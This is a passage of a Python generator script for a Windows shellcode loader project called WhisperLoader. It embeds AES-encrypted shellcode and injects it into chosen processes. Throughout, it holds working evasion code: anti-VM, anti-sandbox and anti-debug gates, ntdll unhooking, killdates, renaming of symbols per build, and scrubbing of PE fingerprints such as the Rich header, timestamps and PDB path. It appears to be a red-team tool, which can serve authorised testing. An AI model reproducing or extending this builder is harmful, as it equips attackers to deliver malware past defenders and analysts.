    return not any(c in line for c in '/*"(') and line.rstrip().endswith((";", "=", "{", ","))


def collect_symbols(files: dict) -> list:
    """Functions and globals defined or declared at column 0 of the .c/.h files, the WL_* / WLH_* macros of
    Generated.h and the labels of the assembly files. Windows API names never make it in: the template's own
    definitions are the only source, so a rename cannot break a system call."""
    names = []
    for path, text in files.items():
        if path.suffix.lower() in (".s", ".asm"):
            names += [m[1] or m[2] or m[3] for m in RENAME_ASM_LABEL.finditer(text)]
            continue
        if path.name == "Generated.h":
            names += re.findall(r"^#define (WL\w+)", text, re.M)
            continue
        for line in text.splitlines():
            if not line or line[0] in "# \t}{/" or RENAME_SKIP.match(line):
                continue
            m = RENAME_FUNC.match(line)
            if m:
                names.append(m[1])
            elif _is_global(line):
                names += _declarators(line)
    ordered = list(dict.fromkeys(names))
    return [n for n in ordered if n not in RENAME_EXEMPT and not n.startswith("_")]     # _-led names belong to the CRT (entry points, hooks)


def build_rename_map(symbols: list, rng: random.Random, taken: set) -> dict:
    """old -> 'Wl' + 8 alphanumeric characters, unique against every identifier already in the tree."""
    used = set(taken)
    out = {}
    for old in symbols:
        while True:
            new = "Wl" + "".join(rng.choices(string.ascii_uppercase, k=1) + rng.choices(string.ascii_letters + string.digits, k=7))
            if new not in used:
                break
        used.add(new)
        out[old] = new
    return out


def apply_rename(files: dict, rename: dict) -> dict:
    """Word-boundary substitution over every emitted file (comments and debug strings included)."""
    if not rename:
        return files
    rx = re.compile(r"\b(" + "|".join(sorted(rename, key=len, reverse=True)) + r")\b")
    return {p: rx.sub(lambda m: rename[m[0]], t) for p, t in files.items()}

_identifiers = None


def template_symbols() -> set:
    """Symbols the template defines: functions, globals, assembly labels (collect_symbols) and every macro.
    An export name must not be one of them (--rename would change it, or it would redefine the symbol)."""
    global _identifiers
    if _identifiers is None:
        files = {p: p.read_text(encoding="utf-8", errors="surrogateescape") for p in WL_DIR.iterdir()
                 if p.suffix in EMIT_SUFFIXES and p.name not in ("Generated.h", "Generated.c")}
        _identifiers = set(collect_symbols(files)) | {m for t in files.values() for m in re.findall(r"^\s*#\s*define\s+([A-Za-z_]\w*)", t, re.M)}
    return _identifiers


# ---------------------------------------------------------------------------------------------------------------
# Project patch / copy

def _replace_once(text: str, old: str, new: str) -> str:
    if text.count(old) != 1:
        raise RuntimeError(f"vcxproj anchor not found exactly once: {old}")
    return text.replace(old, new)


# Visual Studio version -> the platform toolset it brings. A project fixed on one toolset does not build on a
# newer Visual Studio that has only its own, and one without a toolset asks for the v100 of Visual Studio 2010.
TOOLSETS = (("18.0", "v145"), ("17.0", "v143"))


def _toolsets(indent: str) -> str:
    """The PlatformToolset elements of one configuration group: the toolset of the Visual Studio in use.
    Any other version gets the last one named, and /p:PlatformToolset=... overrides everything."""
    lines = [f"{indent}<PlatformToolset Condition=\"'$(PlatformToolset)' == '' and '$(VisualStudioVersion)' == '{version}'\">{toolset}</PlatformToolset>"
             for version, toolset in TOOLSETS]
    return "\n".join(lines + [f"{indent}<PlatformToolset Condition=\"'$(PlatformToolset)' == ''\">{TOOLSETS[-1][1]}</PlatformToolset>"])


def patch_vcproj(text: str, exe_name: str, is_dll: bool, debug: bool, gui: bool = False) -> str:
    """Apply the build choices to a copy of WhisperLoader.vcxproj (x64 configurations only)."""
    text = text.replace("\r\n", "\n")                           # a CRLF working copy (git autocrlf) keeps the anchors valid
    m = re.search(r"<ItemDefinitionGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='Release\|x64'\">.*?</ItemDefinitionGroup>", text, re.S)
    if not m:
        raise RuntimeError("vcxproj: Release|x64 ItemDefinitionGroup not found")
    block = m.group(0)
    if not debug:
        block = _replace_once(block, "<GenerateDebugInformation>true</GenerateDebugInformation>", "<GenerateDebugInformation>false</GenerateDebugInformation>")
    text = text.replace(m.group(0), block)

    if not gui:                                     # the template's x64 groups link the windowless default EXE (wmainCRTStartup); a console
        for cfg in ("Debug|x64", "Release|x64"):    # EXE or a DLL is a console program with the CRT's own entry point
            m = re.search(rf"<ItemDefinitionGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='{re.escape(cfg)}'\">.*?</ItemDefinitionGroup>", text, re.S)
            if not m:
                raise RuntimeError(f"vcxproj: {cfg} ItemDefinitionGroup not found")
            block = _replace_once(m.group(0), "<SubSystem>Windows</SubSystem>", "<SubSystem>Console</SubSystem>")
            # The entry point goes with it. It is matched on its own, whatever the indentation: the two elements are the
            # anchor, not the template's spacing.
            block, removed = re.subn(r"[ \t]*<EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>[ \t]*\n?", "", block)
            if removed != 1:
                raise RuntimeError(f"vcxproj anchor not found exactly once in {cfg}: <EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>")
            text = text.replace(m.group(0), block)

    if is_dll:                                     # before the TargetName insertion, which edits the same two groups
        for cfg in ("Debug|x64", "Release|x64"):
            anchor = f"<PropertyGroup Condition=\"'$(Configuration)|$(Platform)'=='{cfg}'\" Label=\"Configuration\">\n    <ConfigurationType>Application</ConfigurationType>"
            text = _replace_once(text, anchor, anchor.replace("Application", "DynamicLibrary"))

    for cfg in ("Debug|x64", "Release|x64"):                     # the output name of both x64 configurations
        anchor = f"<PropertyGroup Condition=\"'$(Configuration)|$(Platform)'=='{cfg}'\" Label=\"Configuration\">"
        text = _replace_once(text, anchor, f"{anchor}\n    <TargetName>{exe_name}</TargetName>")

    text = re.sub(r"([ \t]*)<PlatformToolset>[^<]*</PlatformToolset>", lambda m: _toolsets(m.group(1)), text)
    return text


def copy_project(out: Path) -> Path:
    """Copy the solution and sources (no build output, no caches) to the output directory; returns the project directory."""
    (out / "WhisperLoader").mkdir(parents=True)
    for name in ("WhisperLoader.sln", "LICENSE", "NOTICE", "README.md"):
        shutil.copy2(REPO / name, out / name)
    dst = out / "WhisperLoader"
    for src in sorted(WL_DIR.rglob("*")):
        rel = src.relative_to(WL_DIR)
        if not src.is_file() or any(part in ("x64", ".vs", "__pycache__") for part in rel.parts) or src.suffix == ".user":
            continue
        if src.name in ("Generated.h", "Generated.c"):
            continue
        (dst / rel).parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst / rel)
    return dst


def clean_pe(path: Path, rng: random.Random) -> dict:
    """Scrub build fingerprints from a built PE: the Rich header, the timestamps (COFF, export, resource), the
    checksum and the Debug directory with the data it points at (the PDB path). Section headers are not touched:
    they carry no timestamp, and their virtual sizes are what the Windows loader maps."""
    data = bytearray(path.read_bytes())
    size = len(data)
    name = path.name

    def need(end: int, what: str) -> None:
        if end > size:
            raise ScrubError(f"{name}: not a PE file, or truncated: {what} is cut off at the end of the file")

    def u16(off: int) -> int:
        need(off + 2, "a header field")
        return struct.unpack_from("<H", data, off)[0]

    def u32(off: int) -> int:
        need(off + 4, "a header field")
        return struct.unpack_from("<I", data, off)[0]

    need(0x40, "the DOS header")
    e_lfanew = u32(0x3C)
    if e_lfanew + 24 > size:
        raise ScrubError(f"{name}: not a PE file (e_lfanew 0x{e_lfanew:X} lies outside the file)")
    if data[e_lfanew:e_lfanew + 4] != b"PE\x00\x00":
        raise ScrubError(f"{name}: not a PE file (no PE signature)")
    # Rich header: XOR-masked with a key, 'DanS'^key at its start and 'Rich' + key at its end, behind the DOS stub
    rich = data.find(b"Rich", 0x40, e_lfanew - 4)
    start = 0x80                                               # the DOS stub is 0x40 bytes long; the header, if any, starts after it
    if rich != -1:
        dans = bytes(b ^ k for b, k in zip(b"DanS", data[rich + 4:rich + 8]))
        at = data.find(dans, 0x40, rich)
        if at != -1:
            start = at
    if start < e_lfanew:
        data[start:e_lfanew] = b"\x00" * (e_lfanew - start)
    nsections = u16(e_lfanew + 6)
    opt_size = u16(e_lfanew + 20)
    opt = e_lfanew + 24
    magic = u16(opt)
    if magic not in (0x10B, 0x20B):
        raise ScrubError(f"{name}: not a PE file (optional-header magic 0x{magic:X})")
    dd = opt + (112 if magic == 0x20B else 96)                 # the data directories: PE32+ after 112 bytes, PE32 after 96
    ndirs = u32(dd - 4)
    if ndirs > 16 or opt_size < dd - opt + 8 * ndirs:
        raise ScrubError(f"{name}: not a PE file (SizeOfOptionalHeader {opt_size}, NumberOfRvaAndSizes {ndirs})")
    sec = opt + opt_size
    need(sec + 40 * nsections, "the section table")
    now = int(datetime.now(timezone.utc).timestamp())
    stamp = rng.randrange(now - 365 * 86400, now)
    struct.pack_into("<I", data, e_lfanew + 8, stamp)           # IMAGE_FILE_HEADER.TimeDateStamp
    struct.pack_into("<I", data, opt + 64, 0)                   # IMAGE_OPTIONAL_HEADER.CheckSum: stale after every edit

    def file_off(rva: int, length: int, what: str) -> int:
        """File offset of rva..rva+length, which has to lie inside one section."""
        for i in range(nsections):
            vsize, va, raw_size, raw_ptr = struct.unpack_from("<IIII", data, sec + 40 * i + 8)
            if va <= rva and rva + length <= va + max(vsize, raw_size):
                off = raw_ptr + rva - va
                need(off + length, what)
                return off
        raise ScrubError(f"{name}: {what} (RVA 0x{rva:X}) is outside every section")

    if ndirs > 0 and u32(dd):                                   # IMAGE_EXPORT_DIRECTORY.TimeDateStamp
        struct.pack_into("<I", data, file_off(u32(dd), 40, "the export directory") + 4, stamp)
    if ndirs > 2 and u32(dd + 16):                              # IMAGE_RESOURCE_DIRECTORY.TimeDateStamp
        struct.pack_into("<I", data, file_off(u32(dd + 16), 16, "the resource directory") + 4, 0)
    debug = 0
    if ndirs > 6:
        dbg_rva, dbg_size = struct.unpack_from("<II", data, dd + 48)
        if dbg_rva and dbg_size:
            dbg = file_off(dbg_rva, dbg_size, "the Debug directory")
            for i in range(dbg_size // 28):                     # IMAGE_DEBUG_DIRECTORY entries
                data_size, _, raw_ptr = struct.unpack_from("<III", data, dbg + 28 * i + 16)
                if data_size and raw_ptr and raw_ptr + data_size <= size:      # the CodeView record with the PDB path
                    data[raw_ptr:raw_ptr + data_size] = b"\x00" * data_size
            debug = dbg_size // 28
            data[dbg:dbg + dbg_size] = b"\x00" * dbg_size
            struct.pack_into("<II", data, dd + 48, 0, 0)
    path.write_bytes(data)
    return dict(rich=rich != -1, timestamp=stamp, sections=nsections, debug=debug, resource=bool(ndirs > 2 and u32(dd + 16)))


def render_makefile(d: dict) -> str:
    """Cross-build recipe for the generated project: make (Linux with mingw64-gcc installed) / CC=gcc make (msys2 mingw64 shell)."""
    srcs = sorted(p.name for p in WL_DIR.iterdir() if p.suffix in (".c", ".S") and p.name != "Generated.c") + ["Generated.c"]
    link = "-shared" if d["is_dll"] else ("-municode -mwindows" if d["gui"] else "-municode")
    linked = "nothing beyond the CRT is linked in" + ("" if not d["debug"] else " except OutputDebugStringA, which --debug logs through")
    return f"""\\
# Generated by whispergen.py - cross-compiles the WhisperLoader tree with mingw-w64 (x86_64-w64-mingw32-gcc).
#   make                      (Linux with mingw64-gcc installed)      make CC=gcc    (msys2 mingw64 shell)
#   -> {d['file_name']}          all Nt*/kernel32 imports are resolved at run time: {linked}
# CC is set with '=' on purpose: make predefines CC = cc, so 'CC ?=' would silently build with the host compiler.
# -std=gnu17: RunSyscall is declared with an empty parameter list, which C23 (the default from GCC 15 on) reads as no parameters.
CC      = x86_64-w64-mingw32-gcc
CFLAGS  ?= -std=gnu17 -O2 -Wall -Wno-unknown-pragmas -Wno-array-bounds -mrdrnd -fno-ident -DUNICODE -D_UNICODE -D_WIN32_WINNT=0x0A00
LDFLAGS ?=

SRC     := WhisperLoader
SRCS    := $(addprefix $(SRC)/,{" ".join(srcs)})
OBJS    := $(patsubst $(SRC)/%.c,build/%.o,$(patsubst $(SRC)/%.S,build/%.o,$(SRCS)))
TARGET  := {d['file_name']}

all: $(TARGET)

$(TARGET): $(OBJS)
\t$(CC) {link} -o $@ $^ $(LDFLAGS)

build/%.o: $(SRC)/%.c | build
\t$(CC) $(CFLAGS) -c $< -o $@

build/%.o: $(SRC)/%.S | build
\t$(CC) $(CFLAGS) -c $< -o $@

build:
\tmkdir -p build

clean:
\trm -rf build

.PHONY: all clean
"""


def sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def format_label(d: dict) -> str:
    """The 'format' row of the summary and of README.generated.md: an EXE also says which of its two forms it is."""
    label = f"{d['format']} ({d['file_name']})"
    return label if d["is_dll"] else f"{label}, {'windowless' if d['gui'] else 'console'}"


def render_readme(args, d: dict, argv: list, rename: dict) -> str:
    """Reproducibility record: the exact command, seed, key, every switch and the rename map."""
    def onoff(v):
        return "on" if v else "off"

    rows = [
        ("format", format_label(d)),
        ("seed", "0x%016X" % d["seed"] if d["seed"] is not None else "(random)"),
        ("key (hex)", d["key"].hex()),
        ("hash algorithm / seed", f"{d['hash_alg']} / 0x{d['hash_seed']:08X}"),
        ("payload encryption", "AES-256-CBC" if d["encrypt"] else "none (--no-encrypt, raw bytes)"),
        ("payload", "1-byte placeholder (ret), no --shellcode given" if d["placeholder"] else f"{d['payload_len']} bytes from --shellcode"),
    ]
    if d["is_dll"]:
        rows.append(("exports", ", ".join(d["exports"]) + f"   (each `void NAME(void)` runs the pipeline once)"))
    rows += [
        ("build switches", f"SPAWN_HARDENED_CHILDREN={d['harden_children']}  TNC_WAIT_TIMEOUT_MS={d['tnc_timeout_ms']}  WL_DEBUG={d['debug']}"
                           + (f"  WL_AUTOSTART={d['autostart']}" if d["is_dll"] else "")),
        ("helper modules", ", ".join(n for n, v in (("--anti-vm", d["no_vm"]), ("--anti-parent", d["anti_parent"]),
                                                   ("--anti-sandbox", d["anti_sandbox"]), ("--unhook-ntdll", d["unhook_ntdll"])) if v) or "none"),
        ("expected parents", ", ".join(d["parents"]) or "(default)"),
        ("delays (ms)", f"sleep={d['sleep_ms'][0]}-{d['sleep_ms'][1]}  sleep-base={d['sleep_base_ms']}  chunk-delay={d['chunk_delay_ms'][0]}-"
                        f"{d['chunk_delay_ms'][1]}  flip-delay={d['flip_delay_ms'][0]}-{d['flip_delay_ms'][1]}"),
        ("target / exclude", f"{', '.join(d['targets']) or 'any'} / {', '.join(d['excludes']) or 'none'}   context-keyed={d['context_keyed']} "
                             f" interactive={d['interactive']}"),
        ("floors", f"uptime>={d['min_uptime']}min cpus>={d['min_cpus']} ram>={d['min_ram_gb']}GiB disk>={d['min_disk_gb']}GiB procs>={d['min_procs']}"),
        ("randomisation", f"candidates={onoff(not args.no_addr_random)} page-order={onoff(d['page_order_random'])} "
                          f"chunks={onoff(d['chunk_random'])} stub-mutate={onoff(not args.no_stub_mutate)} wipe-headers={onoff(d['wipe_headers'])}"),
        ("symbol rename", f"{len(rename)} symbols" if rename else "off"),
    ]
    L = ["# Generated WhisperLoader project", "",
         "Written by `tools/whispergen.py`: most values below are baked into `WhisperLoader/Generated.h` / `Generated.c`.",
         "The same command with the same `--seed` reproduces byte-identical files (into an empty directory: remove the old `-o DIR` first); "
         "an EXE project generated before the windowless default needs `--console` added to its recorded command.", "",
         "```", "python3 tools/whispergen.py " + " ".join(shlex.quote(a) for a in argv), "```", ""]
    L += ["| setting | value |", "|---|---|"]
    L += [f"| {k} | {v} |" for k, v in rows]
    L += ["", "## Build", "", "```", f"make -C <this directory>            # Linux + mingw64-gcc   (output: {d['file_name']})",
          "msbuild WhisperLoader.sln /p:Configuration=Release /p:Platform=x64    # Windows + Visual Studio",
          "```", "",
          "The mingw-w64 CRT imports a few helper routines of its own (`__ms_vsnprintf` and friends); they are a",
          "known, accepted footprint of the toolchain, not of the loader.", ""]
    if rename:
        L += ["## Symbol map (--rename)", "", "| template symbol | renamed |", "|---|---|"]
        L += [f"| `{o}` | `{n}` |" for o, n in rename.items()]
        L.append("")
    return "\n".join(L)


# ---------------------------------------------------------------------------------------------------------------
# Command line

def parse_range(text: str, flag: str) -> tuple:
    m = re.fullmatch(r"(\d+)(?:-(\d+))?", text)
    if not m:
        raise Usage(f"{flag}: expected N or N-M, got '{text}'")
    lo, hi = int(m[1]), int(m[2] or m[1])
    if hi < lo:
        raise Usage(f"{flag}: MAX must be >= MIN")
    return lo, hi


def parse_date_ft(text: str, flag: str, end_of_day: bool) -> int:
    try:
        day = datetime.strptime(text, "%Y-%m-%d").replace(tzinfo=timezone.utc)
    except ValueError:
        raise Usage(f"{flag}: expected YYYY-MM-DD, got '{text}'")
    if end_of_day:
        day += timedelta(hours=23, minutes=59, seconds=59)
    ft = int((day - FILETIME_EPOCH).total_seconds()) * 10_000_000
    if ft < 0:
        raise Usage(f"{flag}: {text} is before 1601-01-01, the start of the FILETIME epoch")
    return ft


def parse_int(text: str) -> int:
    """argparse type of --seed: decimal or 0x / 0o / 0b prefixed."""
    try:
        return int(text, 0)
    except ValueError:
        raise argparse.ArgumentTypeError("expected an integer (decimal, 0x, 0o or 0b)") from None


def split_list(text) -> list:
    return [n.strip() for n in text.split(",") if n.strip()] if text else []


# (flag, destination) of every option that takes a string: an empty one is a mistake, never "the default"
STRING_OPTIONS = (("--shellcode", "shellcode"), ("--exports", "exports"), ("--preset", "preset"), ("--cc", "cc"), ("--out", "out"),
                  ("--pe", "pe"), ("--target", "target"), ("--exclude", "exclude"), ("--parent", "parent"), ("--sleep", "sleep"),
                  ("--killdate", "killdate"), ("--notbefore", "notbefore"), ("--os-build", "os_build"), ("--chunk-delay", "chunk_delay"),
                  ("--flip-delay", "flip_delay"), ("--key", "key"), ("--hash-seed", "hash_seed"), ("--hash-algo", "hash_algo"),
                  ("--exe-name", "exe_name"))
# An --exports name becomes a C identifier next to windows.h: a keyword of C or a macro of that header cannot be one
RESERVED_EXPORT_NAMES = frozenset("""
    auto break case char const continue default do double else enum extern for goto if inline int long register
    restrict return short signed sizeof static struct switch typedef union unsigned void volatile while alignas
    alignof bool true false nullptr NULL TRUE FALSE far near small interface min max IN OUT OPTIONAL VOID CONST BYTE
    WORD DWORD CHAR WCHAR BOOL FLOAT INT UINT LONG ULONG BOOLEAN SHORT USHORT HANDLE ERROR DELETE IGNORE YIELD
    CreateFile DeleteFile CopyFile MoveFile LoadLibrary GetProcAddress GetMessage SendMessage MessageBox ReadFile
    WriteFile CloseHandle GetCurrentTime GetTickCount Sleep
""".split())


def build_parser() -> argparse.ArgumentParser:
    if sys.stdout.isatty() and "NO_COLOR" not in os.environ:
        desc = banner(color=color_ok(sys.stdout)) + "\n\nGenerate a configured WhisperLoader project from a shellcode .bin."
    else:
        desc = f"whispergen {__version__} - generate a configured WhisperLoader project from a shellcode .bin"
    p = argparse.ArgumentParser(prog="tools/whispergen.py", description=desc, epilog=EPILOG,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    o = p.add_argument_group("options")
    o.add_argument("--shellcode", "--bin", metavar="FILE", help="shellcode .bin to embed (non-empty file); omitted: a one-byte ret placeholder")
    fmt = o.add_mutually_exclusive_group()
    fmt.add_argument("--dll", action="store_true", help="emit a DLL (default): the --exports functions, each runs the pipeline once")
    fmt.add_argument("--exe", action="store_true", help="emit a windowless executable (wmain) instead of the DLL")
    o.add_argument("--console", action="store_true", help="EXE only: a console program; each of the three role processes opens a console window")
    o.add_argument("--exports", "--export", metavar="LIST",
                   help="comma-separated DLL export names, each a C identifier (a short list of C keywords and common `windows.h` macros is refused); "
                        "each `void NAME(void)` runs the pipeline once (default: Execute)")
    o.add_argument("--no-encrypt", action="store_true", help="embed the shellcode as raw bytes instead of AES-256-CBC")
    o.add_argument("--selftest", action="store_true", help="AES NIST vectors + hash cross-checks, exit 1 on FAIL (also runs before every generation)")
    o.add_argument("--preset", choices=("baseline", "hardened"),
                   help="flag sets: baseline = unhardened reference, hardened = all helper modules on except --anti-vm")
    o.add_argument("--cc", metavar="CC", default="x86_64-w64-mingw32-gcc",
                   help="mingw-w64 compiler --build uses on Linux (default x86_64-w64-mingw32-gcc)")
    o.add_argument("-o", "--out", metavar="DIR", help="output project directory, created if missing; an existing one must be empty (default: dist/<exe-name>)")
    o.add_argument("--in-place", action="store_true", help="write into this repo instead of a project copy: WhisperLoader/Generated.h + Generated.c, the Makefile and README.generated.md (ignores -o; the repository's own .vcxproj is left as it is)")
    o.add_argument("--build", action="store_true",
                   help="build after generating: msbuild on Windows, otherwise the generated Makefile with the mingw-w64 cross compiler")
    o.add_argument("--pe", metavar="FILE", help="only scrub an already-built PE (no generation)")

    b = p.add_argument_group("behaviour")
    b.add_argument("--target", metavar="LIST", help="comma-separated base image names to inject into (case-insensitive, stored as hashes)")
    b.add_argument("--exclude", metavar="LIST", help="comma-separated base image names never to select")
    b.add_argument("--no-context-key", action="store_true", help="do not bind the payload key to the (single) --target name")
    b.add_argument("--interactive", action="store_true",
                   help="only inject into desktop programs of the signed-in user: same logon session, no app container, medium integrity (elevated and system processes are left alone)")
    b.add_argument("--sleep-base", metavar="MS", type=int, default=0,
                   help="jittered sleeps of MS..1.5*MS before target discovery, every 16 TNC chunks and before the RW -> RX flip (default 0 = off)")
    b.add_argument("--timeout", metavar="MS", type=int, default=5000,
                   help="TNC_WAIT_TIMEOUT_MS: ceiling per TNC chunk, and for the Flipper's wait on the patch APC (default 5000)")
    b.add_argument("--no-harden", action="store_true", help="spawn the Writer/Flipper children without the hardened mitigation policy")
    b.add_argument("--sleep", metavar="SEC[-SEC]", default="0", help="jittered NtDelayExecution before anything else; accelerated clocks fail the run")
    b.add_argument("--killdate", metavar="DATE", help="YYYY-MM-DD (UTC): exit silently afterwards")
    b.add_argument("--notbefore", metavar="DATE", help="YYYY-MM-DD (UTC): exit silently before")
    b.add_argument("--os-build", metavar="MIN[-MAX]", help="run only on these PEB.OSBuildNumber values (one value = exact)")
    b.add_argument("--chunk-delay", metavar="MS[-MS]", default="0", help="random pause between TNC chunks")
    b.add_argument("--flip-delay", metavar="MS[-MS]", default="0", help="Flipper pause before the RW -> RX flip")
    b.add_argument("--autostart", action="store_true", help="DLL only: DllMain starts the pipeline when the host is not rundll32.exe")
    b.add_argument("--no-addr-random", action="store_true", help="keep the original fixed allocation candidate list")
    b.add_argument("--no-page-order", action="store_true", help="commit pages sequentially")
    b.add_argument("--no-chunk-random", action="store_true", help="one maximal TNC chunk per 0xFFFE bytes")
    b.add_argument("--no-wipe-headers", action="store_true", help="keep the loader's PE headers in memory")

    h = p.add_argument_group("heuristic")
    h.add_argument("--anti-vm", "--no-vm", dest="anti_vm", action="store_true",
                   help="exit on the CPUID hypervisor bit / vendor string or a VM vendor string in the SMBIOS tables")
    h.add_argument("--anti-parent", action="store_true", help="exit unless the parent process image is one of the --parent names")
    h.add_argument("--parent", metavar="LIST", help="expected launcher image names for --anti-parent (default explorer.exe; each at most 63 characters)")
    h.add_argument("--anti-sandbox", "--sandbox-checks", dest="anti_sandbox", action="store_true",
                   help="anti-debug gates, process / RAM / uptime floors and known sandbox user and computer names: exit silently when any fails")
    h.add_argument("--unhook-ntdll", action="store_true",
                   help="map a fresh copy of ntdll.dll from disk and restore its .text before any API resolution")
    h.add_argument("--min-uptime", metavar="MIN", type=int, help="minimum boot uptime in minutes (default 10, needs --anti-sandbox)")
    h.add_argument("--min-cpus", metavar="N", type=int, help="minimum processor count (default 2, needs --anti-sandbox)")
    h.add_argument("--min-ram-gb", metavar="N", type=int,
                   help="minimum physical RAM in GiB, counted strictly - a machine sold as 4 GB reports a little under 4 (default 4, needs --anti-sandbox)")
    h.add_argument("--min-disk-gb", metavar="N", type=int,
                   help="minimum total size of the system drive in GiB, counted strictly - a 64 GB disk holds 59.6 GiB (default 60, needs --anti-sandbox)")
    h.add_argument("--min-procs", metavar="N", type=int, help="minimum process count (default 25, needs --anti-sandbox)")

    s = p.add_argument_group("static")
    s.add_argument("--debug", action="store_true", help="WL_DEBUG=1 and keep debug info in the Release vcxproj")
    s.add_argument("--rename", action=argparse.BooleanOptionalAction,
                   help="seeded per-build renaming of the template's functions, globals, macros and assembly labels (not with --in-place; "
                        "--no-rename turns a preset's renaming off)")
    s.add_argument("--seed", metavar="INT", type=parse_int,
                   help="deterministic generation: key material, renames, algorithm choice, every random choice "
                        "(the build key is derived from it: a seeded build's key is no secret unless --key is given as well)")
    s.add_argument("--key", metavar="HEX64", help="32-byte build key (default: from --seed, else random; or the root of the context key)")
    s.add_argument("--hash-seed", metavar="HEX8", help="WL_HASH_SEED XORed into every API/module/name hash (default: random, 0 disables)")
    s.add_argument("--hash-algo", "--hash", dest="hash_algo", choices=HASH_ALGS + ("random",), default="crc32",
                   help="API/module/name hash algorithm; random picks one per build (default crc32)")
    s.add_argument("--no-stub-mutate", action="store_true", help="emit the original fixed 0x23-byte restore stub layout")
    s.add_argument("--no-clean-pe", action="store_true", help="skip the PE scrub after --build")
    s.add_argument("--exe-name", metavar="NAME", default="WhisperLoader", help="output file name without extension (default WhisperLoader)")
    return p


def validate(args, parser) -> None:
    def fail(msg):
        raise Usage(msg)

    for flag, dest in STRING_OPTIONS:
        if getattr(args, dest) == "":
            fail(f"--{flag}: must not be empty")
    if args.pe:
        if not Path(args.pe).is_file():
            fail(f"--pe: '{args.pe}' is not a file")
        return
    if args.selftest:
        return
    if args.shellcode:
        if not Path(args.shellcode).is_file():
            fail(f"--shellcode: '{args.shellcode}' is not a file")
        try:
            args.payload = Path(args.shellcode).read_bytes()
        except OSError as e:
            fail(f"--shellcode: cannot read '{args.shellcode}': {e.strerror or e}")
        if not args.payload:
            fail("--shellcode: file is empty")
    if args.key is not None and not re.fullmatch(r"[0-9a-fA-F]{64}", args.key):
        fail("--key: expected 64 hex characters")
    if args.hash_seed is not None and not re.fullmatch(r"[0-9a-fA-F]{8}", args.hash_seed):
        fail("--hash-seed: expected 8 hex characters")
    args.hash_seed = int(args.hash_seed, 16) if args.hash_seed is not None else None
    if not 100 <= args.timeout <= 3_600_000:
        fail("--timeout: 100..3600000 ms")
    if not 0 <= args.sleep_base <= 2_000_000_000:                    # its 1.5x jitter must still fit a UINT32
        fail("--sleep-base: 0..2000000000 ms")
    if not re.fullmatch(r"[A-Za-z0-9_.-]{1,60}", args.exe_name) or args.exe_name.startswith(("-", ".")):
        fail(f"--exe-name: '{args.exe_name}' must match [A-Za-z0-9_.-]{{1,60}} and not start with '.' or '-'")
    args.exe_base = re.sub(r"\.(exe|dll)$", "", args.exe_name, flags=re.I)
    if not args.exe_base or re.fullmatch(r"(?i)con|prn|aux|nul|com[1-9]|lpt[1-9]|conin\$|conout\$", args.exe_base):
        fail(f"--exe-name: '{args.exe_name}' must be a name Windows can create a file under")
    args.exports = split_list(args.exports) if args.exports else []
    if args.exports and args.exe:
        fail("--exports only applies to the DLL form (drop --exe)")
    if args.autostart and args.exe:
        fail("--autostart only applies to the DLL form (drop --exe)")
    if args.console and not args.exe:
        fail("--console only applies to the EXE form (pass --exe)")
    for e in args.exports:
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,63}", e):
            fail(f"--exports: '{e}' must be a C identifier (letters, digits, underscore; max 64 chars)")
        if e in template_symbols() or e.startswith(("WL_", "WLH_")):
            fail(f"--exports: '{e}' collides with a template symbol")
        if e in RESERVED_EXPORT_NAMES:
            fail(f"--exports: '{e}' is a C keyword or a windows.h macro, not a usable identifier")
    if len(set(args.exports)) != len(args.exports):
        fail("--exports: duplicate name")
    if len(args.exports) > 16:
        fail("--exports: at most 16 names")
    if args.rename and args.in_place:
        fail("--rename rewrites every emitted file: use -o DIR (not --in-place)")
    args.parents = split_list(args.parent) if args.parent else list(DEFAULT_PARENTS)
    if args.parent and not args.anti_parent:
        fail("--parent requires --anti-parent")
    for n in args.parents:
        if not re.fullmatch(r"[\x20-\x7e]{1,63}", n):
            fail(f"--parent: '{n}' must be 1-63 printable ASCII characters (the loader keeps 63 characters of an image name)")
    for flag, names in (("--target", split_list(args.target)), ("--exclude", split_list(args.exclude))):
        for n in names:
            if not re.fullmatch(r"[\x20-\x7e]{1,255}", n):
                fail(f"{flag}: '{n}' must be 1-255 printable ASCII characters")
    targets = split_list(args.target)
    if targets and not args.no_context_key and not args.no_encrypt and len(targets) > 1:
        fail("context-keying supports exactly one --target; use --no-context-key for a list")

    args.sleep = parse_range(args.sleep, "--sleep")
    args.chunk_delay = parse_range(args.chunk_delay, "--chunk-delay")
    args.flip_delay = parse_range(args.flip_delay, "--flip-delay")
    if args.sleep[1] > 0xFFFFFFFF // 1000:                           # seconds, turned into a UINT32 of milliseconds
        fail(f"--sleep: at most {0xFFFFFFFF // 1000} seconds")
    for flag, r in (("--chunk-delay", args.chunk_delay), ("--flip-delay", args.flip_delay)):
        if r[1] > 0xFFFFFFFF:
            fail(f"{flag}: at most {0xFFFFFFFF} ms")
    if args.os_build:
        args.os_build = parse_range(args.os_build, "--os-build")
        if args.os_build[1] == 0:
            fail("--os-build: MAX must not be 0")
        if args.os_build[1] > 0xFFFF:                                 # PEB.OSBuildNumber is a USHORT
            fail("--os-build: at most 65535")
    else:
        args.os_build = (0, 0)
    args.notbefore = parse_date_ft(args.notbefore, "--notbefore", False) if args.notbefore else 0
    args.killdate = parse_date_ft(args.killdate, "--killdate", True) if args.killdate else 0
    if args.killdate and args.notbefore and args.killdate < args.notbefore:
        fail("--killdate must not be before --notbefore")

    thresholds = {k: getattr(args, k) for k in ("min_uptime", "min_cpus", "min_ram_gb", "min_disk_gb", "min_procs")}
    given = {k: v for k, v in thresholds.items() if v is not None}
    for k, v in given.items():
        if v < 0:
            fail(f"--{k.replace('_', '-')}: must not be negative")
        if v > 0x7FFFFFFF:
            fail(f"--{k.replace('_', '-')}: must be at most 2147483647")
    if given and not args.anti_sandbox:
        fail(f"--{next(iter(given)).replace('_', '-')} requires --anti-sandbox")
    for k, v in dict(min_uptime=10, min_cpus=2, min_ram_gb=4, min_disk_gb=60, min_procs=25).items():
        if getattr(args, k) is None:
            setattr(args, k, v)

    out_given = args.out is not None
    args.out = Path(args.out) if args.out else Path("dist") / args.exe_base
    if not args.in_place:
        if args.out.exists() and not args.out.is_dir():
